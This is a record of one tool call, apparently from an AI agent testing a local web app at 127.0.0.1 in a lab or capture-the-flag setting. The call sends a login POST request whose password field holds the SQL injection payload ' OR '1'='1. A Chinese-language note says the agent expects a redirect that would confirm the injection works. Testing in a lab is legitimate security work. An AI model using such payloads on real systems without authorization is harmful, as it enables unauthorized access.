# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 预期302确认password字段也存在SQL注入","directly_call_identifier":"post_sqli_password_first","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin\u0026password=' OR '1'='1","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32784/index.php"}}
```

